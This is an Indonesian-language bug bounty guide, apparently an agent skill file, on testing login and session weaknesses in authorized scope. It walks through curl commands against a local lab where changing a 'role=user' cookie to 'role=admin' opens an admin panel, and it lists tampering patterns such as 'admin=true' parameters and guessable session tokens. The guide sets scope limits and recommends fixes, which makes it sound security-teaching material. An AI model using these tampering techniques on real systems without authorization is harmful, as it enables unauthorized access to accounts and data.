---
name: vuln-auth-bypass
description: Uji kelemahan login dan sesi di dalam scope resmi dan buktikan akses tanpa kredensial yang sah. Pakai saat menemukan login, reset password, token sesi, atau pengecekan role, dan saat perlu menulis dampak auth bypass untuk laporan bounty tanpa tool brute force.
---

# Auth Bypass dari Sudut Pemburu Bug

Auth bypass terjadi bila pengecekan identitas atau role bisa dilewati tanpa kredensial yang sah. Bentuknya bermacam, tapi polanya sama: server percaya pada sesuatu yang bisa diubah pengguna.

Batas: hanya uji di lab sendiri atau di program bounty resmi. Uji dengan akun demomu sendiri. Jangan memakai tool brute force. Jangan mencoba kredensial orang lain. Jangan mengunci akun orang lain dengan percobaan login berulang.

Sumber rujukan terverifikasi lewat API GitHub pada 2026-12-13, lihat `CURATION.md`: OWASP WSTG dan OWASP CheatSheetSeries.

## Pola yang dicari

- Role di sisi klien: role disimpan di cookie atau localStorage dan dipercaya server tanpa cek ulang.
- Parameter istimewa: parameter seperti `admin=true`, `role=admin`, atau `is_admin=1` yang mengubah hak akses.
- Token sesi yang bisa ditebak: sesi berupa angka berurutan atau nama pengguna mentah.
- Reset password yang bocor: token reset terlihat di respons atau bisa ditebak.
- Login tanpa rate limit: percobaan login tanpa batas. Ini dicatat sebagai temuan, bukan dipakai untuk brute force.

## Langkah 1. Petakan alur login

Catat endpoint login, nama cookie sesi, dan cara server mengenali role. Baca request dan respons login sampai paham sebelum mengubah apa pun.

## Langkah 2. Uji satu perubahan kecil

Ubah satu hal dalam satu waktu dan catat responsnya. Contoh perubahan: ganti nilai cookie role, tambah parameter admin, atau hapus cookie sesi lalu minta halaman yang butuh login.

## Contoh input ke output nyata di lab repo ini

Jalankan lab dulu:

```bash
python3 examples/lab/lab.py
```

Login demo:

```bash
curl -s -X POST -d "username=demo&password=demo1234" "http://127.0.0.1:8766/login"
```

Output nyata dari tes di VM ini pada 2026-12-13:

```text
<h1>Login berhasil</h1><p><a href='/dashboard'>Ke dashboard</a></p>
```

Login memberi cookie `session=demo` dan `role=user`. Panel admin menolak role user:

```bash
curl -s -o /dev/null -w "HTTP %{http_code}\n" -H "Cookie: session=demo; role=user" "http://127.0.0.1:8766/admin"
```

Output nyata:

```text
HTTP 403
```

Ubah cookie role menjadi admin:

```bash
curl -s -H "Cookie: session=demo; role=admin" "http://127.0.0.1:8766/admin"
```

Output nyata:

```text
<h1>Panel admin</h1><p>Data rahasia demo: total pengguna 3.</p>
```

Server percaya pada cookie role tanpa cek ulang. Itu bukti privilege escalation di lab ini. Halaman yang butuh login juga menolak tanpa cookie sesi:

```bash
curl -s -o /dev/null -w "HTTP %{http_code}\n" "http://127.0.0.1:8766/dashboard"
```

Output nyata:

```text
HTTP 401
```

## Langkah 3. Bedakan bypass dan salah konfigurasi akun

- Bypass: akses didapat tanpa kredensial yang sah, misalnya ubah cookie atau parameter.
- Akun default: login berhasil dengan kredensial default seperti admin dan admin. Ini temuan kredensial default, bukan bypass. Laporkan apa adanya dan jangan mengubah password akun itu.

## Langkah 4. Tulis dampak

Dampak auth bypass diukur dari hak yang didapat dan dari data yang bisa diakses:

- Baca admin: lihat data semua pengguna, pengaturan, atau laporan.
- Tulis admin: ubah pengaturan, hapus data, atau buat akun baru.
- Ambil alih akun: masuk sebagai pengguna lain tanpa passwordnya.

Contoh kalimat dampak untuk laporan: "Role admin hanya disimpan di cookie dan tidak dicek di server. Pengguna biasa bisa menjadi admin hanya dengan mengubah nilai cookie role."

## Perbaikan yang disarankan

- Simpan role dan hak akses di server, ikat ke sesi, jangan percaya pada nilai dari klien.
- Pakai token sesi acak yang panjang dan tidak bisa ditebak, dan hapus sesi saat logout.
- Batasi percobaan login per akun dan per IP, dan kunci sementara sesudah gagal berulang.
- Pakai autentikasi dua faktor untuk akun admin dan akun sensitif.
